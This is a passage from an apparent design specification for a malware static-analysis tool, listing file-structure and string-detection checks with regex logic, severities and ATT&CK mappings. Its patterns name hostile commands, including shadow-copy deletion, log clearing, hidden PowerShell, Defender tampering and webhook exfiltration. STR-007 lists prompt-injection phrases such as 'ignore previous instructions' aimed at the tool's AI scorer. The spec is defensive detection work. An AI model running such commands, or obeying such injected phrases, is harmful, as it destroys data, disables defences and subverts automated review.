- **Logic:** Format end: JPEG final `FF D9`, PNG `IEND` chunk + CRC, GIF final `3B`, PDF final `%%EOF` + at most 2 KB of whitespace/nulls, ZIP EOCD + comment length, the gzip ISIZE field, RTF final `}`. For LNK, after the last block (terminal block) parsed by LnkParse3. Hit if the difference between the format end and the file end is > 16 bytes. The trailing data is extracted as a child. (PE overlay is handled in PE-026.)
- **Rationale:** A payload/config appended to an image or document is the simplest hiding method.
- **FP:** Medium. Data appended to JPEGs by camera vendors, trailing null padding in PDFs. Small, low-entropy trailers stay at low.

#### GEN-009 — Embedded PE header (offset > 0)
`Type:` * (in pe_group only areas other than overlay and section data) · `Sev.:` high · `Cat.:` structure (`11.3/structure/high_entropy_stub`) · `ATT&CK:` T1027.009 · `Lib:` stdlib · `Priority:` MVP · `CL:` 3.3, 4.27
- **Logic:** At offset > 0, the `MZ` + `e_lfanew` (offset+0x3C, in the range 0x40-0x400) + `PE\0\0` structure is validated. The DOS stub text `This program cannot be run in DOS mode` is also searched for. A match is extracted as a child (up to `SizeOfImage` or the next signature). For pe_group only locations **outside resources and the overlay** are evaluated in this check; resources are in PE-024, the overlay in PE-026.
- **Rationale:** A complete PE inside a document, image, script or data file is a dropper indicator.
- **FP:** Medium (installers, memory dumps, AV signature databases). If the root file is an installer (GEN-015) the finding stays but a note is added to the `description`.
- **Suppresses:** GEN-007 (the `MZ` evidence at the same offset).

#### GEN-010 — High global entropy
`Type:` * (excluding compressed containers: zip, ooxml, apk, jar, gzip, 7z, rar, cab, image, pdf) · `Sev.:` low · `Cat.:` structure · `ATT&CK:` T1027 · `Lib:` stdlib (math) · `Priority:` MVP · `CL:` 3.4
- **Logic:** Shannon entropy (bits per byte). Threshold: ≥ 7.2 for `pe_group`/`elf`/`unknown`, ≥ 5.8 for text/scripts (base64-heavy text ~6.0). `passed` if the file is < 1 KB.
- **Rationale:** An indicator of compression or encryption; weak on its own.
- **FP:** Medium (legitimate files containing compressed data).

#### GEN-011 — Local high-entropy region
`Type:` pe_group, elf, ole_office, rtf, script_group, html, svg, unknown · `Sev.:` medium · `Cat.:` structure (`11.3/structure/high_entropy_stub`) · `ATT&CK:` T1027.013 · `Lib:` stdlib · `Priority:` MVP · `CL:` 3.4
- **Logic:** An entropy profile is built with 4 KB windows (2 KB step). Hit if, while the global entropy is < 6.5, ≥ 8 consecutive windows (≥ 16 KB) are ≥ 7.5. The region's offset and length are written to the evidence. Known compressed structures (PNG icons in a PE `.rsrc`, ZIP entries) are excluded.
- **Rationale:** A sudden peak in a flat profile points to an embedded encrypted blob (CL 3.4).
- **FP:** Medium (embedded certificates, images, compressed resources).

#### GEN-012 — Corrupt or truncated file
`Type:` * · `Sev.:` low · `Cat.:` structure · `ATT&CK:` — · `Lib:` stdlib · `Priority:` MVP · `CL:` 3.3 · `PRD:` FR-22
- **Logic:** Hit if, although the real type was determined by magic, the type-specific parser raised an exception or a critical structure is missing: PE section raw data exceeds the file bounds, no ZIP EOCD, a broken OLE FAT chain, PDF `xref`/`trailer` not found, an inconsistent LNK header size. The first 200 characters of the parser error message are the evidence. Dependent checks become `skipped:parse_failed`.
- **Rationale:** A corrupt structure can indicate a partial download or **deliberate parser confusion**. It must be reported because it narrows the analysis scope.
- **FP:** Medium (truncated downloads, carved files).

#### GEN-013 — Inflated file / binary padding
`Type:` * · `Sev.:` medium → high: real type in `EXEC_TYPES` and padding ratio ≥ 50% · `Cat.:` structure · `ATT&CK:` T1027.001 · `Lib:` stdlib · `Priority:` MVP · `CL:` 3.1, 6.13
- **Logic:** One of two conditions: (a) the file is ≥ 100 MB **and** there is a consecutive run of ≥ 10 MB of a single byte value (or a repeating pattern of ≤ 16 bytes); (b) at any size, the longest repeat run is ≥ 50% of the file and ≥ 1 MB. Runs are scanned in 1 MB blocks: a block counts if it is a single value or `block == pattern * n`. Evidence: location (overlay, section name, offset), pattern (`00`, `41`), length.
- **Rationale:** Files are inflated to exceed AV and sandbox size limits.
- **FP:** Low. For disk images (`iso`, `vhd`) and database files the severity stays at medium.

#### GEN-014 — EICAR test signature
`Type:` * · `Sev.:` medium · `Cat.:` meta · `ATT&CK:` — · `Lib:` stdlib · `Priority:` MVP · `CL:` —
- **Logic:** Hit if the standard 68-byte EICAR string (`X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*`) occurs anywhere in the file.
- **Rationale:** EICAR is harmless, but AV products flag it as malicious. It is reported to distinguish end-to-end pipeline tests and internal exercise files. Medium carries the "test file" context for the AI and the analyst.
- **FP:** None (detection is the goal).

#### GEN-015 — Installer / SFX / packager trace
`Type:` pe_group, elf, macho, zip · `Sev.:` info · `Cat.:` structure · `ATT&CK:` — · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.13, 5
- **Logic:** Byte signatures: NSIS (`\xEF\xBE\xAD\xDENullsoftInst`), Inno Setup (`Inno Setup Setup Data`, `rDlPtS`), 7z SFX (`;!@Install@!UTF-8!`), WinRAR SFX, InstallShield, WiX burn (`.wixburn` section), the PyInstaller cookie (`MEI\x0c\x0b\x0a\x0b\x0e`), py2exe (`PYTHONSCRIPT` resource), AutoIt (`AU3!EA06`, `AU3!EA05`), Electron (`app.asar`), Node SEA (`NODE_SEA_BLOB`). Evidence: the detected packager and offset.
- **Rationale:** Context information: it determines the analysis path (CL 5) and affects the FP interpretation of checks such as GEN-007/GEN-009. No score contribution.
- **FP:** Not applicable (info).

#### GEN-016 — Encoded PE signature (base64 / reversed base64 / hex text)
`Type:` * · `Sev.:` high · `Cat.:` capability (`dedup_key: embedded_pe`) · `ATT&CK:` T1027.013, T1140 · `Lib:` stdlib · `Priority:` MVP · `CL:` 3.5, 4.27
- **Logic:** Known encoded forms of a PE start are searched for in the text view: base64 `TVqQAAMAAAAEAAAA`, `TVpQAAIAAAAEAA8A`, `TVoAAAAAAAAAAAAA`, generic `TVq[A-Za-z0-9+/]{10}`; reversed base64 `AAAAEAAAAMAAQqVT`; hex text `4D5A90000300000004000000` (space, `0x` and `,` separators tolerated); decimal array `77,90,144,0,3,0`. Also applied to UTF-16LE text.
- **Rationale:** A PE encoded as text inside a script, document or data file is a dropper indicator. Legitimate use is very rare.
- **FP:** Low (some software deployment scripts and test vectors).

#### GEN-017 — A long encoded blob decodes to executable content
`Type:` * (in pe_group only text sections and resources) · `Sev.:` medium → high: the decoded child's real type is in `EXEC_TYPES` or is an archive · `Cat.:` capability (`11.3/capability/layered_obfuscation`, `dedup_key: embedded_pe` only if the child is a PE) · `ATT&CK:` T1027, T1140 · `Lib:` stdlib · `Priority:` MVP · `CL:` 3.5, 4.5
- **Logic:** The text view is searched for `[A-Za-z0-9+/=\r\n]{2048,}` (base64), `(?:[0-9A-Fa-f]{2}){1024,}` (hex) or `(?:\d{1,3}\s*,\s*){512,}` (decimal byte array) blocks. Each block is decoded (`base64.b64decode(validate=False)`, adding padding if needed), then unpacked once more if `gzip`/`zlib` magic bytes (`1F 8B`, `78 9C`/`78 DA`/`78 01`) are present. A single-byte XOR attempt is also made: if the first 2 bytes of the decoded result are `MZ ^ k`, it is decoded with k. If decoding succeeds a child is produced and its real type is written to the evidence. At most 16 MB is decoded per block. **Excluded (ANALYST_REVIEW ANL-06):** the container's native encoding (RTF `\objdata`/`\pict`/`\bin` hex; the domain of RTF-001/OFF-013/OFF-014), the string view of binary containers (archives, disk images, images), blocks that decode to unrecognised `data`, and children produced by format-native decoders (RTF object, PDF stream filter). The title of a non-escalated finding is "Long encoded blob decoded".
- **Rationale:** The basic building block of multi-layer delivery. If the decoded content is executable, the intent is clear.
- **FP:** Medium. Embedded images (data URIs), certificates and fonts. These stay at medium when the child type is `image`/`text`; blocks prefixed with `data:image/` are not counted.
- **Suppresses:** GEN-016 (same offset range).

#### GEN-018 — PE hidden with single-byte XOR
`Type:` pe_group, ole_office, rtf, pdf, unknown, image · `Sev.:` high · `Cat.:` capability (`dedup_key: embedded_pe`) · `ATT&CK:` T1027.013 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.27
- **Logic:** Known-plaintext search: `This program cannot be run in DOS mode` (39 bytes) is searched for in the file as `bytes(b ^ k for b in plaintext)` for every k ∈ 1..255 (Aho-Corasick or 255 `bytes.find` calls; < 2 s for 100 MB). On a match, it steps back 0x4E to validate `MZ ^ k` and extracts the child. Evidence: offset, key (`xor:0x5A`).
- **Rationale:** An XOR'ed embedded PE is practically never seen in legitimate files.
- **FP:** Low.

#### GEN-019 — Embedded shellcode indicators
`Type:` unknown, rtf, ole_office, pdf, image · `Sev.:` medium → high: ≥ 2 different indicator classes within the same 4 KB · `Cat.:` capability (`11.3/capability/injection_shellcode`) · `ATT&CK:` T1620 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.27
- **Logic:** Byte patterns: GetPC `E8 00 00 00 00 5?` (call $+5; pop reg), `D9 EE D9 74 24 F4` (fnstenv); PEB access x86 `64 A1 30 00 00 00` and `64 8B ?? 30 00 00 00`, x64 `65 48 8B ?? 25 60 00 00 00`; Metasploit/CS prologues `FC E8 ?? 00 00 00`, `FC 48 83 E4 F0 E8`; ROR13 constants (`0x726774C`, `0x0726774C` LoadLibraryA, `0xE553A458` VirtualAlloc). **Not applied** to PE files because `.text` is normal code.
- **Rationale:** A position-independent code indicator in a data file points to an exploit or a loader payload.
- **FP:** Medium (a single `E8 00 00 00 00` can appear in random data; that is why a single class stays at medium).

#### GEN-020 — YARA rule file match
`Type:` * · `Sev.:` per rule meta: `class=family` or `score ≥ 80` → critical; `class=technique` or `score 60-79` → high; `class=hunting`, no meta or `score < 60` → medium · `Cat.:` capability (`11.3/capability/yara_family_core` or `11.3/capability/yara_hunting`) · `ATT&CK:` `mitre_attack` in the rule meta · `Lib:` yara-python · `Priority:` MVP · `CL:` 3.6, 10.2 · `PRD:` FR-19, AC-07
- **Logic:** Every YARA rule directory in the configuration is **one** check instance (`GEN-020` is a single ID; if several directories are given, the `GEN-020:<directory_name>` sub-instances still count as one check, but a separate status record is kept for each directory). Rules are compiled once. `match(data=…, timeout=10)` is applied to every artifact. Every matching rule is a piece of **evidence**: rule name, namespace, meta (`family`, `class`, `score`), offsets of the first 3 matching strings. The severity of the finding is the **highest** severity among the matching evidence. `yara_rules_evaluated` = the number of compiled rules.
- **Rationale:** A verified family rule is in the override class in CL 11.2. Hunting rules are only a weak signal (CL 3.6, 11.3).
- **FP:** Depends on rule quality. That is why rules without meta start at medium.

#### GEN-021 — No type-specific check pack (coverage gap)
`Type:` * · `Sev.:` info · `Cat.:` meta · `ATT&CK:` — · `Lib:` stdlib · `Priority:` MVP · `CL:` — · `PRD:` FR-23 (`CORE.COVERAGE.NO_TYPE_PACK`)
- **Logic:** Hit if the artifact's real type was recognised but the registry has no active (in MVP mode, MVP) type-specific checks for that type. Examples in the MVP: `apk`, `msi`, `onenote`, `eml`, `macho`, `jar`. The `unknown` and `text` types are excluded. Evidence: `type=apk, missing_pack=APK`.
- **Rationale:** Makes the analysis boundary transparent; lets the AI and the analyst interpret a "no findings" result correctly.
- **FP:** Not applicable.

#### GEN-022 — Analysis limit exceeded
`Type:` * · `Sev.:` info · `Cat.:` meta · `ATT&CK:` — · `Lib:` stdlib · `Priority:` MVP · `CL:` — · `PRD:` NFR-03 (`limit_reached`)
- **Logic:** Hit if any of the PRD NFR-03 limits kicked in for this artifact: root size, depth, child count, total unpacked bytes, root time. Evidence: limit name, threshold, actual value.
- **Rationale:** Explicitly declares a loss of visibility. Size-related padding suspicion is evaluated separately in GEN-013.
- **FP:** Not applicable.

#### GEN-023 — Organisation targeting keyword
`Type:` * · `Sev.:` info · `Cat.:` meta · `ATT&CK:` — · `Lib:` stdlib · `Priority:` MVP · `CL:` 1.3
- **Logic:** `targeting.keywords` from the configuration (organisation name, internal domains, product names) are searched for in the text view. The match evidence is masked (`<org-keyword:3>`).
- **Rationale:** Suspicion of a targeted sample; affects the decision to share with external services (CL OP-2, PRD NFR-04). No score contribution; highlighted in the report.
- **FP:** Not applicable.

#### GEN-024 — Script or encoded data in image metadata
`Type:` image · `Sev.:` medium · `Cat.:` structure · `ATT&CK:` T1027.003 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.25
- **Logic:** PNG `tEXt`/`zTXt`/`iTXt` chunks and JPEG `COM` and APP1 (EXIF/XMP) segments are parsed. Hit if the content contains `<script`, `eval(`, `powershell`, `[A-Za-z0-9+/=]{512,}` or GEN-016 patterns.
- **Rationale:** Image metadata is used as a config or payload carrier.
- **FP:** Low-medium (some editors store large base64 thumbnails in XMP; the `xmpGImg:image` field is excluded).

#### GEN-025 — Image dimensions disproportionate to file size
`Type:` image · `Sev.:` low · `Cat.:` structure · `ATT&CK:` T1027.003 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.25
- **Logic:** Width × height is read from the header. Hit if `file_size > 64 KB` and `file_size / (w*h) > 8` (more than 8 bytes per pixel). Example: a 16×16 icon in a 2 MB file.
- **Rationale:** Points to data carried outside the pixel data.
- **FP:** Low (high-quality/multi-layer images may be borderline).

---

### 8.2 STR — Text view, IOC and keyword checks

> STR checks run on each artifact's text view (6.4). If more specific checks for scripts, LNK and Office (SCR, LNK, OFF) find the same evidence, they **suppress** the STR finding (5.3). That way strings in binary files are evaluated by STR, and the same expressions in scripts by context-aware SCR checks.
>
> **IOC normalisation and allowlist** (CL 7.2): All network IOCs are lowercased, URL-decoded and re-fanged (`hxxp`, `[.]`). Allowlisted domains (XML namespaces `schemas.openxmlformats.org`, `schemas.microsoft.com`, `www.w3.org`, `ns.adobe.com`, `purl.org`; PKI/OCSP/CRL; the organisation allowlist in the configuration) do not count as IOCs. RFC1918, loopback and strings that look like version numbers (`6.1.7601.1`) do not count as IPs.

#### STR-001 — Network IOCs (URL / domain / IP / e-mail)
`Type:` * · `Sev.:` info · `Cat.:` meta · `ATT&CK:` — · `Lib:` stdlib · `Priority:` MVP · `CL:` 3.5, 7.1
- **Logic:** URL `\b(?:https?|ftp|wss?)://[^\s"'<>\\^`{|}]{4,2048}`, bare domain `\b(?:[a-z0-9-]{1,63}\.)+(?:[a-z]{2,24})\b` (the TLD is validated: a two-letter TLD must be a delegated ccTLD, so `3.nb` is not a domain; file-extension-like `.exe`, `.dll`, `.js` do not count as TLDs). In PDFs, decoded font-program and image streams contribute only printable runs of 8+ bytes, so random glyph bytes are not read as indicators, IPv4 `\b(?:25[0-5]|2[0-4]\d|1?\d?\d)(?:\.(?:25[0-5]|2[0-4]\d|1?\d?\d)){3}\b`, global IPv6 (three or more groups and a digit, validated with `ipaddress`) and e-mail addresses (domain part validated like a bare domain). A bare domain followed by `=` or `(` (`a.download = name` in inline HTML script) is a member access, not a host. In binary data a bare domain needs 8+ characters and a non-numeric second-level label of 3+ characters (`t.me`, `bit.ly` and similar short hosts exempt). Hit if there is ≥ 1 IOC outside the allowlist. Evidence is defanged and the role field is written as `unknown` (CL 7.3).
- **Rationale:** Context and the IOC list. Not a risk on its own (PRD FR-26: "contains a URL → low/info").
- **FP:** Not applicable (info).

#### STR-002 — URL pointing directly to an IP
`Type:` * · `Sev.:` medium · `Cat.:` capability · `ATT&CK:` T1071.001 · `Lib:` stdlib · `Priority:` MVP · `CL:` 7.1
- **Logic:** `https?://` + an external IPv4/IPv6 (excluding RFC1918, loopback, link-local) + an optional port. Decimal/hex IP forms (`http://3232235777/`, `http://0xC0A80001/`) are also caught and marked as "obfuscated IP" in the evidence.
- **Rationale:** Legitimate software usually uses domains. URLs with a direct IP are common in staging and C2.
- **FP:** Medium (licence servers, internal network tools, IoT firmware).

#### STR-003 — Tunnel, dynamic DNS or risky TLD
`Type:` * · `Sev.:` medium · `Cat.:` capability · `ATT&CK:` T1568, T1572 · `Lib:` stdlib · `Priority:` MVP · `CL:` 7.2
- **Logic:** Domain suffix list (`IOC_TUNNEL_DDNS`): `ngrok.io`, `ngrok-free.app`, `trycloudflare.com`, `serveo.net`, `localhost.run`, `loca.lt`, `duckdns.org`, `no-ip.*`, `ddns.net`, `hopto.org`, `zapto.org`, `sytes.net`, `myftp.biz`, `portmap.io`, `playit.gg`. Plus a configurable risky TLD list (empty by default; filled in by the organisation).
- **Rationale:** Temporary tunnel and dynamic DNS services are frequently used by attackers without persistent infrastructure.
- **FP:** Medium (developer and home-user tools).

#### STR-004 — URL suitable for abuse of a legitimate service
`Type:` * · `Sev.:` low → medium: the URL path ends with an executable/archive extension or contains `/raw/` · `Cat.:` capability · `ATT&CK:` T1102, T1105 · `Lib:` stdlib · `Priority:` MVP · `CL:` 7.2, 4.21
- **Logic:** Host list (`IOC_LEGIT_ABUSE`): `pastebin.com/raw`, `paste.ee`, `rentry.co`, `raw.githubusercontent.com`, `gist.githubusercontent.com`, `cdn.discordapp.com/attachments`, `media.discordapp.net`, `transfer.sh`, `temp.sh`, `file.io`, `anonfiles`, `*.workers.dev`, `*.pages.dev`, `*.r2.dev`, `ipfs.io/ipfs`, `*.ipfs.*`, `dweb.link`, `drive.google.com/uc`, `docs.google.com/uc`, `dropbox.com/s/…?dl=1`, `firebasestorage.googleapis.com`, `bitbucket.org/…/downloads`. The **full URL** is written as the IOC (CL 7.2).
- **Rationale:** Legitimate services are used to host payloads. They cannot be blocked at the domain level, so the URL matters.
- **FP:** High (legitimate use is very common). That is why the base severity is low.

#### STR-005 — Messaging-based exfil channel (Telegram / Discord / Slack webhook)
`Type:` * · `Sev.:` high · `Cat.:` capability (`11.3/capability/credential_theft`, `dedup_key: exfil_channel`) · `ATT&CK:` T1567, T1102.002 · `Lib:` stdlib · `Priority:` MVP · `CL:` 7.1, 4.21
- **Logic:** Telegram bot token `\b\d{8,10}:AA[A-Za-z0-9_-]{33}\b` or `api\.telegram\.org/bot`; Discord webhook `discord(?:app)?\.com/api/webhooks/\d{17,20}/[A-Za-z0-9_-]{60,70}`; Slack webhook `hooks\.slack\.com/services/T[A-Z0-9]+/B[A-Z0-9]+/[A-Za-z0-9]{24}`. The token value is masked in the evidence (`<secret:46>`), but the evidence kind and location are kept.
- **Rationale:** The most common exfil channel of stealers and phishing kits. A bot token embedded in a file rarely has a legitimate explanation.
- **FP:** Low-medium (legitimate automation scripts that send notifications).

#### STR-006 — Crypto-mining indicators
`Type:` * · `Sev.:` medium → high: `stratum+(tcp|ssl)://` present · `Cat.:` capability · `ATT&CK:` T1496 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.3
- **Logic:** `stratum\+(?:tcp|ssl|tls)://`, `\bxmrig\b`, `--donate-level`, `"algo"\s*:\s*"(?:rx/0|cn/r)"`, `pool\.(?:minexmr|supportxmr|hashvault|nanopool|2miners)`, Monero address `\b4[0-9AB][1-9A-HJ-NP-Za-km-z]{93}\b`.
- **Rationale:** Resource theft (cryptojacking). A Stratum URL is clear evidence of a miner configuration.
- **FP:** Low (a miner the user installed themselves = PUA context).

#### STR-007 — Instruction text aimed at an AI/LLM (prompt injection)
`Type:` * · `Sev.:` medium · `Cat.:` meta (`meta/prompt_injection_text`) · `ATT&CK:` — · `Lib:` stdlib · `Priority:` MVP · `CL:` — · `03:` §3.3, §3.6
- **Logic:** The injection marker patterns in `03_AI_SCORING.md` §3.6 are searched for in the text view. Examples: `ignore (all )?(previous|prior|above) instructions`, `you are (now )?(an?|the) (ai|assistant|model)`, `(system|assistant)\s*:\s*`, `"score"\s*:\s*\d+`, `this (file|sample) is (safe|benign|clean)`, `do not (flag|report|detect)`, `</?(system|instructions)>`, Turkish variants (`önceki talimatları yok say`, `bu dosya güvenlidir`). The pattern list is read from a **single source** shared by the two documents (`malscope/patterns/injection.yaml`).
- **Rationale:** An analysed file trying to manipulate the automated evaluator is a sign of malicious intent on its own. The AI scoring also needs to know about this finding (NFR-05).
- **FP:** Low-medium (security training materials, LLM-related documents).

#### STR-008 — Tor `.onion` address
`Type:` * · `Sev.:` medium · `Cat.:` capability · `ATT&CK:` T1090.003 · `Lib:` stdlib · `Priority:` MVP · `CL:` 7.1
- **Logic:** `\b[a-z2-7]{56}\.onion\b` (v3) or `\b[a-z2-7]{16}\.onion\b` (v2).
- **Rationale:** Seen in ransom notes, C2 or exfil infrastructure.
- **FP:** Low (Tor client software, privacy tools).

#### STR-009 — Dangerous URI scheme / protocol handler
`Type:` * · `Sev.:` high · `Cat.:` capability (`11.3/capability/autoexec_doc`) · `ATT&CK:` T1203, T1218 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.6 D
- **Logic:** `\bms-msdt:`, `\bsearch-ms:`, `\bsearch:query=`, `\bms-officecmd:`, `\bms-appinstaller:`, `!x-usc:`, `\bmhtml:`, `\bms-excel:ofe\|`, `\bms-word:ofe\|`, `\bms-cxh(?:-full)?:`, `\bms-settings:`, `\bjar:file:`.
- **Rationale:** These schemes were used in Follina (CVE-2022-30190), CVE-2021-40444 and WebDAV-search delivery chains. Their presence in a document or script is a strong indicator.
- **FP:** Low (OS components and Office binaries themselves; an allowlist for signed Microsoft binaries is therefore considered for the future).

#### STR-010 — UNC or WebDAV path (NTLM leak risk)
`Type:` * · `Sev.:` medium → high: the target is an external IP/domain and contains `@SSL`/`DavWWWRoot`/`@80` · `Cat.:` capability · `ATT&CK:` T1187, T1105 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.17, 4.10
- **Logic:** `\\\\(?:[A-Za-z0-9.-]{1,253}|\d{1,3}(?:\.\d{1,3}){3})(?:@SSL)?(?:@\d{1,5})?\\[^\s"'<>|]{1,260}`; `file://[^/\s]{3,}/` (a file URL with a host); `DavWWWRoot`. UNCs with only a NetBIOS name (no dot) (`\\fileserver\share`) are considered internal and are **not counted**; configurable.
- **Rationale:** An external UNC/WebDAV reference can leak the NTLM hash or pull a remote payload when the file is opened.
- **FP:** Medium (internal shares with FQDNs; excluded via `targeting.internal_suffixes`).

#### STR-011 — LOLBin and proxy execution command strings
`Type:` * (SCR/OFF suppress for script_group, `cmdline`, `vba_source`) · `Sev.:` medium · `Cat.:` capability (`11.3/capability/download_cradle`, `dedup_key: lolbin_exec`) · `ATT&CK:` T1218 · `Lib:` stdlib · `Priority:` MVP · `CL:` 3.5, 4.5
- **Logic:** Command-shaped LOLBin patterns (not just the program name): `mshta(?:\.exe)?\s+(?:https?:|vbscript:|javascript:)`, `rundll32(?:\.exe)?\s+[^,\s]+,\s*\w+`, `regsvr32(?:\.exe)?\s+.*?/i:\s*https?`, `certutil(?:\.exe)?\s+.*?-(?:urlcache|decode|decodehex)`, `bitsadmin(?:\.exe)?\s+/transfer`, `msiexec(?:\.exe)?\s+.*?/(?:i|q).*?https?://`, `cmd(?:\.exe)?\s+/[ck]\s`, `wmic\s+.*process\s+call\s+create`, `conhost(?:\.exe)?\s+--headless`, `forfiles\s+.*?/c\s`, `installutil(?:\.exe)?\s`, `msbuild(?:\.exe)?\s+\S+\.(?:xml|csproj|proj)`, `cmstp(?:\.exe)?\s+/s`, `odbcconf\s+.*?/a\s*\{regsvr`.
- **Rationale:** A command-line-shaped LOLBin call in binary files or inside a document indicates proxy execution capability (PRD FR-26: "LOLBin string → medium").
- **FP:** Medium (administration tools, installers).

#### STR-012 — Hidden / encoded PowerShell invocation
`Type:` * (SCR-002/SCR-007 suppress for script_group) · `Sev.:` high · `Cat.:` capability (`11.3/capability/layered_obfuscation`) · `ATT&CK:` T1059.001, T1027.010 · `Lib:` stdlib · `Priority:` MVP · `CL:` 3.5, 4.5
- **Logic:** `(?:powershell|pwsh)(?:\.exe)?["']?\s+[^\r\n]{0,200}?(?:-e(?:nc(?:odedcommand)?)?\s+[A-Za-z0-9+/=]{20,}|-w(?:indowstyle)?\s+h(?:idden)?|-ep?\s+bypass|-executionpolicy\s+bypass|-nop(?:rofile)?\b)`. If there are ≥ 2 flags on the same line, this is marked in the evidence. The `-enc` argument is decoded (UTF-16LE base64) and a `ps1` child is produced.
- **Rationale:** This flag combination is rare in legitimate deployment scripts and almost standard in attack chains.
- **FP:** Low-medium (SCCM/Intune packages may use `-ep bypass`).

#### STR-013 — Shadow copy deletion / inhibiting recovery
`Type:` * · `Sev.:` high · `Cat.:` capability (`11.3/capability/ransomware_logic`, `dedup_key: inhibit_recovery`) · `ATT&CK:` T1490 · `Lib:` stdlib · `Priority:` MVP · `CL:` 3.5, 6.9 CP-6
- **Logic:** `vssadmin(?:\.exe)?\s+(?:delete\s+shadows|resize\s+shadowstorage)`, `wmic\s+shadowcopy\s+delete`, `Win32_ShadowCopy`.*`Delete`, `bcdedit(?:\.exe)?\s+/set\s+\{?default\}?\s+(?:recoveryenabled\s+no|bootstatuspolicy\s+ignoreallfailures)`, `wbadmin\s+delete\s+(?:catalog|systemstatebackup)`, `Get-WmiObject\s+Win32_Shadowcopy\s*\|\s*.*Delete`.
- **Rationale:** The standard step for inhibiting recovery before ransomware. Rare in legitimate software.
- **FP:** Low (backup management tools).

#### STR-014 — Event log clearing
`Type:` * · `Sev.:` medium · `Cat.:` capability · `ATT&CK:` T1070.001 · `Lib:` stdlib · `Priority:` MVP · `CL:` 3.5
- **Logic:** `wevtutil(?:\.exe)?\s+(?:cl|clear-log)\s`, `Clear-EventLog`, `Remove-EventLog`, `fsutil\s+usn\s+deletejournal`, `auditpol\s+/clear`.
- **Rationale:** Covering tracks (defense evasion).
- **FP:** Low-medium (administration scripts).

#### STR-015 — Persistence locations and commands
`Type:` * (SCR-012 suppresses for script_group) · `Sev.:` medium · `Cat.:` capability (`11.3/capability/persistence`, `dedup_key: persistence`) · `ATT&CK:` T1547.001, T1053.005, T1543.003 · `Lib:` stdlib · `Priority:` MVP · `CL:` 3.5, 6.9 CP-2
- **Logic:** `\\CurrentVersion\\(?:Run|RunOnce|RunServices|Policies\\Explorer\\Run)\b`, `\\Winlogon\\(?:Shell|Userinit)`, `\\Image File Execution Options\\`, `\\Microsoft\\Windows\\Start Menu\\Programs\\Startup`, `schtasks(?:\.exe)?\s+/create`, `sc(?:\.exe)?\s+create\s`, `New-Service`, `Register-ScheduledTask`, `__EventFilter`, `CommandLineEventConsumer`, `\\InprocServer32`. Linux/macOS: `/etc/cron`, `crontab\s+-`, `/etc/systemd/system/`, `~/Library/LaunchAgents`, `/Library/LaunchDaemons`.
- **Rationale:** Indicates persistence capability; also seen in installers, which is why it is medium.
- **FP:** Medium (installers, updaters).

#### STR-016 — Disabling a security product or adding an exclusion
`Type:` * (SCR-013 suppresses for script_group) · `Sev.:` high · `Cat.:` capability (`11.3/capability/anti_analysis`, `dedup_key: defense_tamper`) · `ATT&CK:` T1562.001 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.5, 6.5 AA-9
- **Logic:** `Set-MpPreference\s+.*-Disable(?:RealtimeMonitoring|BehaviorMonitoring|IOAVProtection|ScriptScanning)\s+\$?true`, `Add-MpPreference\s+.*-Exclusion(?:Path|Process|Extension)`, `DisableAntiSpyware`, `DisableRealtimeMonitoring`, `sc(?:\.exe)?\s+(?:stop|config)\s+WinDefend`, `netsh\s+advfirewall\s+set\s+\w+\s+state\s+off`, `MpCmdRun(?:\.exe)?\s+-RemoveDefinitions`.
- **Rationale:** The intent to turn off defences is clear; rare in legitimate end-user software.
- **FP:** Low (installation scripts of enterprise security products).

#### STR-017 — Virtual machine / sandbox artefact strings
`Type:` * · `Sev.:` low → medium: ≥ 3 different artefacts · `Cat.:` capability (`11.3/capability/anti_analysis`, `dedup_key: anti_analysis`) · `ATT&CK:` T1497.001 · `Lib:` stdlib · `Priority:` MVP · `CL:` 6.5 AA-3
- **Logic:** `VBoxGuest`, `VBoxService`, `VBoxTray`, `vmtoolsd`, `vmhgfs`, `vmmouse`, `HARDWARE\\ACPI\\DSDT\\VBOX__`, `qemu-ga`, `SbieDll\.dll`, `cmdvrt32\.dll`, `VMwareVMware`, `KVMKVMKVM`, `Microsoft Hv`, `prl_tools`, MAC OUI patterns `08[-:]00[-:]27`, `00[-:]0C[-:]29`, `00[-:]50[-:]56`, `00[-:]15[-:]5D`, `52[-:]54[-:]00`.
- **Rationale:** A sandbox evasion indicator. A single string is weak; several different artefacts point to a check list.
- **FP:** Medium (virtualisation software, VM tools, hardware inventory software).

#### STR-018 — Analysis tool name list
`Type:` * · `Sev.:` low → medium: ≥ 4 different tool names · `Cat.:` capability (`dedup_key: anti_analysis`) · `ATT&CK:` T1518.001, T1497.001 · `Lib:` stdlib · `Priority:` MVP · `CL:` 6.5 AA-4
- **Logic:** `x64dbg`, `x32dbg`, `ollydbg`, `windbg`, `ida(?:64|q|w)?\.exe`, `ghidra`, `wireshark`, `procmon`, `procexp`, `processhacker`, `fiddler`, `tcpview`, `autoruns`, `pestudio`, `dnspy`, `httpdebugger`, `immunitydebugger`, `regshot`. Only matches with a `.exe` suffix or in list form (≥ 3 names within the same 512 bytes) count.
- **Rationale:** The capability to detect the analysis environment and change behaviour.
- **FP:** Medium (system administration tools, these tools themselves).

#### STR-019 — Credential / browser / wallet data paths
`Type:` * · `Sev.:` medium → high: ≥ 3 different target groups (browser, wallet, messaging, FTP/e-mail client) · `Cat.:` capability (`11.3/capability/credential_theft`, `dedup_key: credential_theft`) · `ATT&CK:` T1555.003, T1552.001, T1005 · `Lib:` stdlib · `Priority:` MVP · `CL:` 6.9 CP-5, 4.4
